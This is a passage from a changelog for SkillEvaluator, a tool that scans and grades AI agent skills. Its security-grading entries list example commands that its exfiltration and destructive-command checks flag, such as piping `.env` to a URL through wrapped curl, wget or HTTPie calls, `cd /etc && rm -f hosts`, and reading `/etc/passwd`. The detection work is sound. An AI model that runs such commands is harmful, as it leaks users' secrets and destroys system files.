  (clamped into 0 to 1, so `99` scored 1.0), a `behavior_check` reply that
  judged one step twice and skipped another, and a RAGAS goal score other than
  `0.0` or `1.0`. Each is now rejected and retried, and a RAGAS score that is
  not binary falls back to the prompt judge.

- A Tier 1 security scan that SkillSpector reports as partial no longer fails
  with only "reports incomplete analysis (status 'partial')". The error quotes
  up to three completeness exceptions as `path [phase; reason_code;
  analyzers=...]` and, when there are more, counts the incomplete files per
  reason, for example `(incomplete files by reason: runtime_limit 462,
  obfuscated_instruction_text 4)`. For `runtime_limit`, it explains the fix:
  when many files are cut short, a skill that bundles a large corpus hits the
  same SkillSpector time budget on every rerun and needs that material moved
  out of the skill, while a sub-analysis that stopped at its own budget (named
  `<analyzer>_runtime_limit`, such as the SC8 bytecode walk in SkillSpector
  2.12.0) is not affected by bundle size and needs a rerun or a newer
  SkillSpector. A report with both kinds of rows gets both explanations. The
  scan still fails closed as `INCOMPLETE`.

- The Tier 3 `goal_accuracy` RAGAS scorer now produces scores. It passed a
  `SingleTurnSample` to the RAGAS 0.4 collections metric, which takes the
  messages and reference as keyword arguments, so it failed before sending any
  request and every eligible trial (the `openai` provider on the canonical
  endpoint with a judge model outside the GPT-5 and GPT-6 families) fell back
  to the prompt judge with only an info log. These trials now report
  `goal_accuracy` with `"method": "ragas"` instead of `"custom"`, plus
  `judge_model_used`, `judge_reasoning_effort` and `judge_fallback_used`, so
  scores and lift can differ from earlier runs. A RAGAS failure that falls back
  to the prompt judge is logged as a warning with the redacted error, and the
  scorer's OpenAI client is closed after each attempt. A case scored by RAGAS
  in one condition and by the prompt judge in the other is left out of the
  `goal_accuracy` lift and counted in `judge_mixed_cases`, even when both used
  the same model. GPT-5 and GPT-6 judges, including the defaults, are
  unaffected.

- Tier 1 `security` no longer fails a skill, rules, workflows, or plugin
  artifact on SkillSpector agent-threat matches in files no agent reads or
  runs, such as UI strings in HTML, CSS, or `.vue` files, test fixtures,
  documentation, notebooks, images, and lockfiles. Findings stay blocking on
  agent control paths (instructions, references, executables, agent
  configuration, MCP and plugin manifests) and on any file those reference by
  path, file name, skill or plugin root variable or placeholder
  (`${CLAUDE_SKILL_DIR}`, `$SKILL_DIR`, `$SKILL_ROOT`,
  `${CLAUDE_PLUGIN_ROOT}`, `{baseDir}`, `<skill-dir>`), install path, or
  import, without regard to case. Files SkillSpector marks executable, such as
  `.py`, `.js`, `.ts`, and `.tsx` files under `tests/` or `web/`, are executables, so
  their findings and those of any fixture they name stay blocking. An issue
  that SkillSpector reports for several files is suppressed only when every
  one of its occurrences is outside agent control paths. Supply-chain
  findings, YARA malware signatures, and artifact-integrity findings for a
  misleading extension or embedded NUL bytes still apply on every path, and a
  file named as a raster image keeps its findings unless its content is an
  image. A location or occurrence that is missing or escapes the artifact
  through `..` or a symlink keeps its finding. Malformed occurrences, a report
  that serializes fewer occurrences than it counted, an unloadable manifest,
  and an unfinished reference walk keep every affected finding. Suppressed
  issues are left out of the aggregate risk-score gate, counted in a
  `filtered` summary row, and recorded in the JSON report's
  `skillspector_applicability` block. `security-scan` and targets of `unknown`
  type keep the unrestricted scan.

- PII scans no longer report Proton (Steam Play) prefix paths such as
  `compatdata/<appid>/pfx/drive_c/users/steamuser/` as personal macOS paths:
  `steamuser` is the profile name Proton uses for every player. Other user
  names, `steamuser` outside a `pfx/drive_c` prefix, profile paths followed by
  a `..` segment later on the line, and Windows `C:\Users\steamuser` paths are
  still reported. When a Proton path and a personal path share a line, the
  personal path is reported.

- An unrelated `/home/<user>/` path no longer hides a personal home path later
  on the same line; the PII scan drops such paths before it picks the line's
  first match.

## 0.7.2 - 2026-11-03

### Added

- Add reporting to an existing single-job GitHub scan caller while preserving
  its skill folders, thresholds, triggers and shared component. Explicit wrapper
  delegation supports central version-tag updates and retains signed scan
  identity and the resolved workflow commits in published receipts.

- Support CLI setup with verified private GitHub Pages in eligible Enterprise
  Cloud organization repositories. Publication rechecks site access and the
  expected URL before retaining reports and before deployment. Private Pages
  must already be configured by an administrator.

- Allow hosted CI reports and PR comments from scans called through explicitly
  approved reusable workflow wrappers. Direct callers retain the existing setup;
  signed evaluator identity and exact consumer workflow approvals remain required.

- `tier3 select-decoys` selects neighboring skills from a local description-
  embedding catalog and saves a reproducible JSON manifest with scores,
  catalog/model identity, and content hashes. Group evaluations can opt in
  with `skill_workspace.decoy_manifest` in `evals/config.yml`; selected content
  is verified and shared between paired arms without selecting again.
  Explicit helper skills and existing workspace defaults remain unchanged.
  Selections exclude skills bundled inside the target and use portable roots
  for the target's collection. Decoy hashes cover the staged runtime content,
  so evaluation configs and other decoy manifests do not invalidate them.
  Output guards protect evaluation inputs and existing non-manifest files.

- Tier 1 schema validation accepts a list for `metadata.domain` in `SKILL.md`
  (for example `domain: [backend, ai-ml]`) instead of reporting a HIGH
  `Input should be a valid string` finding that also stopped the remaining
  schema checks for that skill. A single string is still accepted and is
  treated as a one-entry list. The parsed value is now always a list: entries
  are trimmed and deduplicated in order, and a missing, null, or blank value
  becomes an empty list. Lists longer than 16 entries and non-string, blank, or
  over-128-character entries are rejected. This adds a length limit that
  `metadata.domain` did not have before: a single string longer than 128
  characters, which used to pass, now fails Tier 1 with a HIGH
  `Field 'metadata.domain'` finding.

### Changed

- Publish updated onboarding templates and CLI metadata while retaining the
  existing verified scanner workflow and immutable container image.

### Documentation

- Keep verified CI templates in the public repository and use one product
  release for Python packages and CI downloads. Update onboarding links to
  avoid relying on separate CI release entries.

### Fixed

- When `validate` finds an unusable Tier 3 source, the terminal and HTML
  report now say which entries or files failed and why, instead of only
  "Create or fix the Tier 3 source ... and rerun validation." The terminal
  lists the errors under the Tier 3 finding when the full CLI report prints
  (`-r cli` or `--verbose`) and otherwise in the compact Tier 3 panel. When
  the run also writes an HTML or JSON report, the terminal shows the first
  five and names that report for the rest; when it writes neither (for example
  `-r cli` alone, or `--verbose` without `-r`), the terminal lists every
  error. The HTML dashboard shows a single error in full or the error count,
  and Full Insights lists every error under Source Validation Errors. The
  errors come from the skill's eval files, so they are printed as plain text
  with terminal control sequences removed. Passing checks and warnings are not
  listed. The JSON report still carries every error under
  `tier3.provenance.source_validation`. Validation rules, gate decisions, and
  the finding's suggestion text are unchanged.

- Tier 2 context deduplication no longer stops valid skills at the
  `scalar_comparison_limit` work limit below its 512-chunk ceiling. The fixed
  25,000,000 scalar-comparison budget stopped 2,048-dimensional embeddings at
  156 chunks and 1,536-dimensional embeddings at 180. The budget is now
  267,911,168, so embeddings of up to 2,048 dimensions reach all 512 chunks.
  Wider embeddings have a lower effective chunk limit (418 chunks at 3,072
  dimensions, 362 at 4,096), which the incomplete-scan error and the JSON
  `work_limit` record now report as `effective_chunk_limit`, next to the
  skill's own `chunk_count`.

- `BENCHMARK.md` score transitions round half-up to one decimal place, keep
  extra decimals for a score near a dimension verdict threshold so it is never
  shown in a higher band (`49.95%`, not `50.0%`), and derive uplift from the
  displayed scores. Whole-percent rounding of each value separately had
  published contradictions such as `58% → 95% (+36 points)` and
  `50% → 50% (+0 points)`. Scores outside 0–1 and invalid recorded baselines
  are shown as `Not available` instead of being published. The public
  benchmark gate (`scripts/ci/check_public_benchmarks.py`) now rejects a
  Results at a Glance cell whose uplift does not equal the displayed difference
  or whose scores are outside 0–100%; consistent whole-number cards from
  earlier releases still pass.

- Tier 3 `custom_only` runs no longer label a condition without a scoreable
  reward, for example one whose attempts all failed, with the standard metric
  set and `skill-evaluator-dimension-mean-v1` policy. That condition's
  `summary.json`, the agent's recorded metrics and score policies,
  `attempt_policy.json`, and the report's score definition now carry the
  `custom-only` metric set and `custom-overall-v1` policy. When a Harbor job
  never started, both conditions' persisted `summary.json` files record that
  metric set and policy. A failed custom-only agent is therefore no longer
  treated as a standard agent. Scores were already cleared for these
  conditions, and observed rewards still determine their own metric set.

- Tier 3 security grading no longer treats `rm -f` or `rm --force` without
  `-r`, `-R`, or `--recursive` as a destructive command. Routine cleanup such as
  `rm -f out.txt && python run.py` or `find . -name '*.pyc' -exec rm -f {} \;`
  received a critical destructive-command finding and a security score of 0.0
  in both graders, which could fail the Security dimension and the Tier 3
  verdict. Force-only deletion keeps the finding when a target resolves under
  `/bin`, `/boot`, `/etc`, `/home`, `/lib*`, `/root`, `/sbin`, `/usr`, or
  `/var` (except `/var/tmp`), or under `~` or `$HOME`. Brace lists and dot
  globs are expanded first, `find -exec rm -f {}` is checked against find's
  start paths, and a relative target resolves against the directory that the
  tool call's `workdir` and each earlier `cd`, `pushd`, or `popd` leave the
  shell in, so `find / -exec rm -f {} +` and `cd /etc && rm -f hosts` keep the
  finding while `(cd /etc && ls); rm -f out.txt` and
  `echo 'run: cd /etc'; rm -f out.txt` do not. This resolution has a
  per-trace work cap; past it, force-only targets keep the finding, as do
  relative targets after one call moves through more than 32 directories.
  Recursive deletion and `xargs rm -f` are graded as before.

- Tier 3 `--stop-on-pass` runs with local-mode Codex no longer fail to finalize
  when Harbor's best-effort Codex cleanup is skipped, for example after a
  timeout or cancellation. Merging the per-attempt jobs now omits the leftover
  `codex-home` and `codex-secrets` directories in each trial's `agent/` or
  `steps/<step>/agent/` directory, including steps whose names span several
  path components, such as `phase/author`, as declared in the trial's
  `result.json`. Their linked `auth.json` made the merge fail closed, and a
  regular-file `auth.json` was copied into the merged job with the Codex
  credential. Symlink and hard-link checks still apply everywhere else,
  including to the same names at any other depth.

- Tier 3 security grading no longer reports a network-exfiltration warning,
  which lowered the Security score to 0.5, when a command only names `curl`,
  `wget`, or HTTPie as data: `apt-get install -y curl`, `which curl`,
  `grep -rn http src/`, `env | grep -i http`, or a client mentioned in a shell
  comment or here-document prose. Every client named after another command is
  now checked with its own upload rules, as for a direct invocation, so
  `find . -exec curl -d @{} URL \;`, `poetry run curl -T .env URL`, and
  `find . -name wget -exec curl -d @.env URL \;` still warn, while a plain
  request through a command that is not a runner, such as `strace -f curl URL`
  or `find . -exec curl URL \;`, is now scored like a direct `curl URL`. A
  mention followed by an HTTP method, an upload flag, or a `key=value` word,
  such as `http POST` in prose, still warns.
  A fixed set of runners that start a command in another host, container, root,
  user, or network namespace, such as `ssh`, `docker`, `docker-compose`,
  `kubectl`, `apptainer`, `chroot`, `systemd-nspawn`, `bwrap`, or
  `ip netns exec`, warns on any client named after it, even one named only as
  data, as in `docker exec app apt-get install -y curl`. That holds when the
  runner is the command itself, including after a compound keyword, function
  header, `case` pattern, or `coproc`, also when glued to it
  (`while true; do ssh host curl URL; done`, `if(ssh host curl URL)`,
  `case x in x)ssh host curl URL;; esac`), when it follows a pass-through
  wrapper such as `strace`, `ionice`, `flock`, or `watch`, and when a function
  that wraps it is called. A runner reached through another command, as in
  `find . -exec ssh host curl URL \;` or
  `git submodule foreach ssh host curl URL`, and a runner outside the set are
  checked only with the client's upload rules.
  Piped or redirected input stays with a text consumer such as `grep`, `awk`,
  `sed`, or `jq`; any other command, loop, `if`, `{ ...; }` group, or function
  body may pass it on, so `cat .env | strace -f http URL`, `< .env http URL`,
  `sudo < .env http URL`, `2>&1 < .env http URL`,
  `case "$1" in *) < .env http URL;; esac`, and
  `while read -r l; do http URL; done < .env` still warn. A function that wraps
  a client, as in `up() { curl "$@"; }; up -d @.env URL` or
  `up(){ curl "$@"; }; up -d @.env URL`, is checked with that client's rules,
  and a `$VAR` command word with no known value, in an action that names curl
  or wget as a word, gets the curl and wget upload rules, as in
  `for c in curl wget; do $c --post-file=.env -q URL; done`. A substitution any of
  whose commands names a client or runner, such as `$(which curl)`,
  `$(env which curl)`, `$(cd /tmp && which curl)`,
  `$(command -v curl 2>/dev/null)`, `$(readlink -f $(which curl))`, or
  `$(which ssh)`, and `$CURL` after a plain, `export`, `declare`, `read`, or
  `printf -v` assignment, resolve to that command; a fallback chain such as
  `$(command -v wget || command -v curl)` is checked once for each name. A
  command printed by `$(echo curl -d @.env URL)` or `$(printf ...)` keeps its
  printed arguments. Both the host checker and the bundled Harbor verifier
  apply these rules.

- `similarity-check --catalog` and `tier2 --catalog` no longer report a skill
  that is already in the local catalog as an `EXACT_DUPLICATE` of its own
  entry, which failed the run. An entry is skipped as the skill's own only when
  its content fingerprint matches, its path ends the skill's path, and more
  than half of up to eight other catalog skills, spread evenly across the
  catalog's path-sorted list, are present unchanged at their recorded paths
  around it. The skip is recorded under
  `self_matches_excluded` and `excluded_catalog_paths`. Verbatim copies and
  same-name skills outside the catalog's tree are still reported; a copy of
  most of the tree, such as a second checkout, counts as the same tree. An
  edited skill whose name, description, or (with `--full-body`) `SKILL.md`
  changed is still compared with its old entry; build the catalog from the tree
  you screen.

## 0.7.1 - 2026-11-02

### Added

- Include `skillevaluator ci init`, `ci status` and `ci demo` in the Python
  package. Guided GitHub onboarding discovers skills, configures checks and
  optional public hosted reports, and opens a reviewable setup PR. An optional
  test PR demonstrates the results. Existing Pages sites and organization
  action restrictions are preserved; private repositories can use checks only.

- Add a visual CLI onboarding guide under GitHub Actions, alongside the manual
  template path. Keep GitHub and GitLab as the two repository-integration choices.

- Allow CI release templates to pin the reviewed report publisher separately
  from the verified scanner workflow and image.

- In local mode (`--env-mode local`), a missing Claude Code, Codex, or OpenCode
  CLI is offered as a pinned npm install into the SkillEvaluator runtime folder;
  without a terminal, the command is printed instead.

- `doctor` and `health-check` take `--tier 1|2|3|all`, so Tier 1 and Tier 2
  readiness can be checked before a run instead of surfacing mid-validation.
  Tier 1 reports each scanner that the `--checks` selection runs: SkillSpector,
  Bandit, Semgrep, Gitleaks, and pip-audit for `dependency`. Each row shows the
  resolved path, any executable override, and the version from a bounded,
  shell-free probe. A scanner fails when it is missing, its override is
  malformed, its probe fails or exceeds `--timeout` (default 60 seconds, at
  most 3600), or it is older than Bandit 1.9.4 or Gitleaks 8. Tier 2 resolves
  the embedding and LLM providers offline. `doctor --tier 2 --verify-models`
  also sends one embedding request and one chat request, each bounded by
  `--timeout` and sent without retries, and reports only the HTTP status and a
  remedy. `--tier all` checks every tier, and a failed tier does not stop the
  next. Without `--tier`, both commands still check Tier 3 only. An option for
  an unselected tier, or `--timeout` for an offline Tier 2 check, is a usage
  error. `tier3 doctor` remains Tier 3-only.

- `--skip-with-skill` on `tier3 evaluate` and the direct `tier3` workflow runs
  only the without-skill baseline arm, for example to calibrate a task set or
  re-measure a baseline after a model change without paying for with-skill
  trials. Only baseline tasks are staged and launched. The run is reported as
  a baseline calibration: `mode` is `baseline_only`, the overall score and best
  agent come from the baseline arm, the with-skill arm is recorded as
  `skipped`, with-skill scores and lift stay unavailable instead of becoming
  0.0 (report tables print `skipped`), and the verdict stays NEUTRAL. The flag
  is mutually exclusive with `--skip-baseline`, keeps the baseline isolation
  rules, and is not accepted by `validate`, so a baseline-only run cannot pass
  a Tier 3 gate.

- Tier 1 sets up SkillSpector 2.13.3 and Gitleaks 8.30.0 on first use from
  pinned, SHA-256-verified releases, without a prompt; Semgrep is optional
  unless `SKILLEVALUATOR_REQUIRE_SEMGREP=1`. `--skip <check>` on `validate` and
  `tier1` leaves a check out and reports it as skipped. A `scanners` row and the
  JSON report record which scanner versions ran.

### Changed

- Shared LLM calls and the Harbor verifier retry HTTP 408, 429, and every 5xx
  response except 501 and 505, including proxy 520–524 and overload 529 errors.
  TLS certificate verification failures stop immediately. The host Bedrock
  path preserves the underlying status and certificate failure through
  LiteLLM wrappers, so generic 500/503 errors do not cause extra attempts.
  This applies to ordinary skill evaluations and other host LLM calls as well
  as plugin evaluations; retry limits and scoring formulas are unchanged.

- The compact `validate` view lists every Tier 3 test case with and without
  the skill, updates the list while trials run, and ends each tier with a short
  "what to fix" list: the problem, then the action. A required scanner that
  could not run counts as "didn't run", not as a failed check.

### Fixed

- PR scan comments show the verdict, quality scores, first actionable fixes and
  report links; full provenance and detailed findings stay in the report.

- Hosted reports use the retained site commit as the Pages deployment identity,
  so repeated publications from one default-branch revision deploy fresh reports.

- Reusable Tier 1 CI always requires Semgrep in scanner subprocesses, so local
  optional-scanner defaults cannot hide missing CI code-scanning coverage.

- Use public, commit-pinned README image URLs so the wordmark and three-tier
  diagram can render in PyPI package descriptions as well as on GitHub.

- On Windows, repository root and source-link detection no longer break for
  repositories in non-ASCII folders. Git's repository path is decoded as a file
  name and its remote URL and branch as UTF-8, instead of with the locale code
  page.

- A chat model that declines to classify a Tier 2 content cluster (a safety
  refusal, which some models return for security-themed skill content) no
  longer marks the scan incomplete and fails `validate` under the default
  `--block-on-dedup`. Tier 2 now reports the refusal as an advisory MEDIUM
  `llm_refused` finding that names the overlapping sections, and the JSON
  report's `llm_analysis` counts it in `clusters_refused`. Other chat-LLM
  failures still leave the scan incomplete. Raise `CONTENT_DEDUP.llm_refused`
  in a policy overlay to keep refusals blocking.

- Tier 1 security scans no longer fail a skill for an exact read-only
  `/etc/passwd` bind mount such as `docker run -v /etc/passwd:/etc/passwd:ro`.
  SkillSpector 2.11.1 and later tags this mount as likely benign but still
  reports a HIGH Credential Access (PE3) finding. That finding is now ignored
  only when it carries both benign-context tags and every `/etc/passwd` on the
  reported source line, read without following links, is the source or target
  of such a mount. The aggregate risk score is recomputed without it. Writable
  or implicit-mode mounts, other paths, same-line reads such as
  `cat /etc/passwd`, aggregated rows, and earlier SkillSpector versions still
  block. Captured SkillSpector 2.13.3 reports cover both mount operands and a
  separate blocking read, and partial LLM-response inspection stays incomplete.
  Static reports are accepted when a provider is available but LLM analysis
  was neither requested nor applied; availability alone is not execution.

- The Tier 1 SkillSpector scan of a skill that references PNG or JPEG images,
  such as a logo shown with `![Logo](assets/logo.png)`, is no longer
  `INCOMPLETE` only because SkillSpector's text pattern analyzers cannot read
  images and report the analysis as `partial`. That gap is now a warning when
  the report shows no other gap and no fatal scope exclusion, and each image
  is a regular, single-link (not hard-linked), non-executable file whose bytes
  have the chunk or marker structure of a PNG or JPEG, is not reached through
  a symlink, and is not in a directory that agents run, load as instructions
  or read as configuration. The gap is accepted for at most 256 images and
  128 MiB of image data in total. The structure check corroborates the file
  type without decoding the image or proving that it renders. PNG IDAT
  compressed data and ancillary chunks, and JPEG entropy-coded data and APPn
  or COM segments, are not inspected and can still carry other bytes. Other
  image formats, files without that structure, and every other partial reason
  still leave the scan `INCOMPLETE`. SkillSpector's own High `AE1` findings for
  images it could not inspect are unchanged.

- Tier 3 plain progress output, which `--progress auto` selects for CI and
  redirected logs, now repeats its `still running` heartbeat every 60 seconds
  instead of every second, so long runs no longer add thousands of identical
  lines per hour. The interactive Rich view still refreshes every second. A
  new `--progress-interval SECONDS` option on `tier3 evaluate` and `tier3 PATH`
  sets the interval explicitly for either view (0.05 to 86400 seconds;
  non-finite values are rejected).

- SkillSpector runs are no longer stopped after a fixed 300 seconds, which ended
  slow `--llm` security scans, such as those on local models, as `INCOMPLETE`
  before SkillSpector's own scan deadline (1,080 seconds in v2.13.3). Each run
  now has a 1,200-second watchdog by default; set
  `SKILLEVALUATOR_SKILLSPECTOR_TIMEOUT_SECONDS` to a positive integer to change
  it (values above 86400 are capped). `SKILLSPECTOR_MAX_WORKFLOW_SECONDS` is now
  forwarded to SkillSpector so its own deadline can be raised as well, and the
  security result records the effective `skillspector_timeout_seconds`
  ([#155](https://github.com/NVIDIA/SkillEvaluator/issues/155)).

## 0.7.0 - 2026-11-02

### Added

- Custom execution backends. An installed package can add an `--env-mode`
  through the `skillevaluator.env_modes` entry-point group, naming an
  `EnvironmentBackendSpec` with a Harbor environment class plus the `--ek`
  kwargs, host variables, prerequisite hook, and optional agent wrappers that
  backend accepts. Custom execution backends follow the same kwarg and
  `runtime_env` policy as Harbor-native backends, may not forward agent,
  provider, or other backends' credentials, cannot replace a built-in mode or
  share a name with another installed package, are not named on published
  benchmark cards, and can be turned off with
  `SKILLEVALUATOR_DISABLE_CUSTOM_BACKENDS=1`.
- The lightweight `publisher` install extra adds the dependencies for verifying
  GitHub-signed execution receipts without installing the Tier 3 runtime.
- Private Python helpers add bounded plugin manifest discovery, component
  inventories, hook/MCP/LSP/settings and permission checks, context estimates,
  dependency and endpoint audits, and local catalog comparisons. Private
  runtime helpers collect canary and hook evidence for explicit callers.
- Support Python 3.14 alongside Python 3.12 and 3.13, including installation
  guidance and CI coverage for tests and built packages.
- Add reusable GitLab CI onboarding and configurable Tier 1 quality thresholds,
  alongside a shared repository integration guide.
- Opt-in `SKILL_EVAL_JUDGE_CHARACTER_FACTS=1` adds bounded, escaped Unicode
  character facts to Tier 3 accuracy, goal-accuracy, and behavior-check prompts
  without normalizing the evidence. The operator setting is verifier-only;
  enabling it selects the prompt-based goal judge instead of the optional RAGAS
  route. Metadata uses the same text rendering as the judge prompts, including
  numeric and nullable fields. Existing prompts remain unchanged when the
  setting is unset.

- `tier3 evaluate` now leads with a case-first summary: a verdict line and one
  row per `evals.json` case. With one agent, each row shows, for with and
  without the skill, the pass count, per-attempt marks (`✓` pass, `✗` fail,
  `⊘` did not run, `·` skipped after a pass) and mean score, plus an effect
  column (`helps`, `hurts`, `both fail`, `better score`, `worse score`,
  `no change`, `inconclusive`). With several agents, each agent gets a column
  showing without-skill → with-skill marks and the pass-rate change. Success
  rate, quality score, and dimensions follow. A "How to improve" list follows,
  capped at three. It puts run errors last and ranks each group by attempts
  lost; each item names the case,
  agent, issue type (`skill`, `skill not used`, `skill hurts`, `environment`,
  `run error`, `eval case`, `missing input`, `goal not met`), one action, and an evidence
  path, and is also written to `what_to_fix.json` in the run directory. When
  nothing needs fixing it prints a one-line "nothing to fix" instead. The
  verdict is `inconclusive` when attempts did not run. The per-evaluator and
  per-dimension tables and metric findings moved behind the new `--verbose`
  flag and remain in `report.html`.
- `goal not met` flags with-skill attempts that pass on the aggregate score
  while the judge scored goal accuracy 0.00 (for example, the agent only asked
  for details).
- `report.html` leads with the same case-based findings: "Verdict at a glance"
  adds the per-case result, the highest-scoring agent versus the biggest skill
  lift, and the goal-not-met count; "Conclusion & Next Steps" and the Insights
  recommendations list the `what_to_fix.json` fixes (or "Nothing to fix").
  Data fixes elsewhere: Pass@K shows attempts passed, a regressed passing
  dimension reads "PASS · regressed" with its weakest signal, resource totals
  are formatted with units and percent change, Attempt Details groups each
  case's with/without rows and marks passes that missed the goal, and Error
  Recovery lists only trials with faults, retries or warnings.
- Reusable GitHub Actions onboarding for complete Tier 1 checks, with
  pinned runtime/workflow consumer templates, affected-skill PR selection,
  optional hosted reports and updated PR feedback. The new guide separates
  basic scanning from publisher setup; public image publication and generated
  release files require a reviewed manual release before consumer use. The
  Tier 1 image is a multi-stage build with precompiled bytecode that ships only
  the locked Semgrep, SkillSpector and SkillEvaluator environments, Gitleaks,
  `ci/` and the license files. A release builds it without cached layers and
  pushes the image it smoke-tested.
- The reusable Tier 1 workflow scans up to four skills at once. The
  `scan-workers` input (1 to 16) changes this, and `1` scans one skill at a
  time. Each worker gets its own private home and temporary directory. Logs,
  annotations and report rows keep skill order, and skills not started when the
  scan time budget runs out are still reported as not evaluated. A timeout,
  Ctrl-C or an error while saving results ends running scans together with
  the scanner tools they started.
- `--quality-config PATH` on `validate`, `quality-check`, and `tier1` loads the
  deterministic quality check's expected Markdown headings from a YAML file
  instead of the built-in list. Each `expected_headers` entry sets a `heading`
  and optional `alternatives`, `points` (default 5), `message`, and
  `suggestion`; omitted message and suggestion text is generated from the
  headings. Without the flag, the packaged `quality-default.yaml` reproduces
  the previous Prerequisites, Limitations, and Troubleshooting checks and
  wording, so default scores are unchanged. An invalid file (bad YAML or
  unparseable values, unknown keys, duplicate keys or headings, non-heading
  values) is rejected before validation starts with exit code 2 and a message
  naming the file and field, even when `--checks` leaves out `quality`. The JSON report, Markdown report,
  and BENCHMARK.md record which config produced the quality score as
  `quality_config` (`packaged` or `custom`, the custom file's name, a
  `sha256:` digest of the normalized rules, and the `--min-score` pass
  threshold, which is kept out of the digest).
- CI-native per-skill HTML pages link Download JSON to the retained
  `skillevaluator-tier1.json` and do not embed a second copy of the report
  JSON. Standalone CLI HTML reports embed it for Export JSON.
- Tier 3 runs can be limited to the first N eval cases with the opt-in
  `--max-cases N` flag on `validate`, `tier3`, and `tier3 evaluate`, or the
  `harbor.max_cases` key in `evals/config.yml`; the CLI value wins. Unset, every
  case runs as before. Cases are taken in staged order (dataset order, or
  task-directory name order for native Harbor tasks) and the same subset runs
  for every agent's with-skill and baseline arms. The dataset snapshot and
  expected-case checks cover only the cases that ran, `run_config.json` records
  the selection as `case_selection`, and a run that skipped cases is reported
  as publication-incomplete in JSON, HTML, and BENCHMARK.md.

- Tier 1 `--llm` security scans of a single skill keep the LLM provenance that
  SkillSpector v2.12.0 and later report: the provider adapter, the model and
  SkillSpector revision behind each LLM analyzer, and the sampling and
  determinism evidence. The Security result in the JSON report carries it as
  `skillspector_llm_provenance`, next to `skillspector_provider_id`, the
  SkillEvaluator provider the scan was bridged from (for example `nv_build`).
  The HTML report, including
  CI pages rendered from the retained Tier 1 JSON, lists it in a collapsible
  Tier 1 LLM Provenance table. The record is also kept when the LLM stage
  fails or SkillSpector does not confirm LLM analysis, as long as
  SkillSpector's JSON output carries a valid record, so the report shows what
  was attempted. Records that do not match SkillSpector's provenance contract or
  that contain endpoint- or credential-shaped values are left out, and older
  SkillSpector releases produce no record.

### Changed

- Hosted GitHub reports verify a separate GitHub-signed execution receipt.
  Enable `id-token: write` in the scan workflow and refresh its approved blob
  when adding hosting; ordinary scans keep their existing read-only permissions.
- Link GitHub and GitLab source templates directly from the README and onboarding
  guides. Keep report, log and PR comment examples in the public repository,
  removing onboarding dependencies on personal demo links.
- GitHub onboarding shows the PR comment example directly on the page and
  explains the two templates and required one-time publisher setup.
- HTML reports use a verdict-led layout with a sidebar and expandable check
  details. The verdict replaces the pass percentage; checks marked Not
  applicable are excluded from passed and executed counts. Publication status
  remains visible on mobile and in print, and blocking/advisory findings retain
  their separate counts.
- The HTML report opens on the answer. The skill name is the page title, and
  the header shows one verdict, the date and version, and Download JSON. A
  summary gives the verdict with a one-line reason, four numbers with one
  definition of a finding, and a Fix first list of up to five places, most
  severe first and linked to their evidence. A scanner that did not finish is
  listed first with its own reason, and two scanners reporting one location
  take one entry. Scanner diagnostics always show and print.
  Failed checks are listed first, raw check IDs get plain names, and
  publication eligibility sits next to the verdict.
- The HTML report, the CI index and the Pages history use one verdict
  vocabulary: Passed, Changes required, Incomplete, Skipped and Neutral. When
  no check ran, the header and the summary both say Skipped. A failing tier
  whose gate does not block shows Failed (advisory). The CI index names the
  same first fix as each skill's report and links to it.
- The SkillEvaluator logo replaces the letter tile and the green square on
  every report page, the CI index and the Pages history. Colors use one
  palette built on the logo greens, with WCAG AA text contrast in light and
  dark themes. The report follows the system theme until the reader picks
  one, and prints dark text on white paper, Tier 3 charts included. No text is
  smaller than 11 px, and short table cells no longer break mid-word.
- Dependency audits inspect pinned package versions without installing packages
  or executing build scripts. Unpinned, URL and other unresolved requirements
  report incomplete coverage instead of executing package resolution.
- The CLI reference now compares the direct `tier1`, `tier2`, and `tier3`
  workflows with `validate --tiers`: which tiers run, Tier 1 dependency and LLM
  stages, report files, and exit codes. It also states that `--tiers` must
  include Tier 1, so Tier 2 or Tier 3 alone runs through its direct workflow.
- Install instructions, the CI recipe, the missing-scanner hint and the Tier 1
  CI image's scanner lock now pin SkillSpector to `v2.13.3` instead of
  `v2.12.0`. With `v2.12.0`, the Tier 1 security check could be `INCOMPLETE`
  or fail for skills with no real issue: valid Python and Perl helpers were
  recorded as only partially inspected
  (`static_parse_limit` or `obfuscated_instruction_text`,
  [NVIDIA/SkillSpector#777](https://github.com/NVIDIA/SkillSpector/pull/777)),
  the bytecode check could hit its time budget while waiting behind other
  analyzers (`runtime_limit`,
  [NVIDIA/SkillSpector#828](https://github.com/NVIDIA/SkillSpector/pull/828)),
  and visible text between HTML comments raised High P2 hidden-instruction
  findings
  ([NVIDIA/SkillSpector#452](https://github.com/NVIDIA/SkillSpector/pull/452)).
  An existing SkillSpector install keeps its version until you rerun the
  install command. `v2.13.3` still does not return structured output for
  Claude 5.5 models, so set `SKILLSPECTOR_MODEL` as before when
  `SKILL_EVAL_LLM_MODEL` names one.
- README and onboarding docs now offer two first-run paths: a lightweight,
  keyless quality check on a bundled skill, or an NVIDIA Build rubric evaluation
  with eligible free prototyping access. Installation adds extras as needed,
  and the guides separate quality results from full scanner and live-agent
  evidence.
- The optional GitHub report publisher downloads only a small
  `skill-evaluator-tier1-evidence-attempt-N` artifact holding `summary.json`
  and each skill's JSON. At 99 skills the download drops from 4.2 MB to
  0.46 MB, and HTML, SARIF and logs no longer count toward its 64 MiB limit.
  A scan from an evaluator revision that does not upload this artifact cannot
  be published. Re-running it reuses that evaluator, so update the scan caller
  and the publisher allowlists, then start a new scan. When an automatic run
  commits nothing new, the publisher skips its Pages deploy and PR comment and
  leaves both to the run that pushed that content. The publisher also installs
  uv into a private environment instead of the runner's system Python, checks
  out only the tool files each job needs and replaces site files atomically.
  It and the PR comment helper share one GitHub client, which rejects sibling
  repository endpoints and NaN or Infinity in JSON for both.
- HTML reports rendered in one process share one compiled template
  environment, so each template compiles once per process instead of once per
  report.

### Documentation

- Give the performance dashboard its own sidebar guide, retain the previous
  Reports & Results link, and explain matching-judge and activation limits on
  comparisons. Clarify the independent per-skill quality threshold, Windows
  Docker setup, and custom-backend and MCP environment controls.

### Fixed

- Tier 3 reports preserve judge-model exclusions when calculating dimension and
  overall lift. Native multi-step results also retain the judge provenance needed
  for those comparisons, so fallback judges cannot turn a regression into an
  apparent improvement. Judge-free cases retain valid lift, bounded report loads
  use the collector's recorded comparisons, and FINAL-strategy trials use only
  the final step's judges. The CLI displays unavailable comparisons as `n/a`.
  Dashboard score differences preserve the same matching-judge lift, including
  unavailable comparisons.
- The LLM judge treats a schema option reported as `unavailable` as a schema
  rejection and retries without it, so OpenAI-compatible endpoints such as
  DeepSeek, which answer `response_format: json_schema` with HTTP 400 and
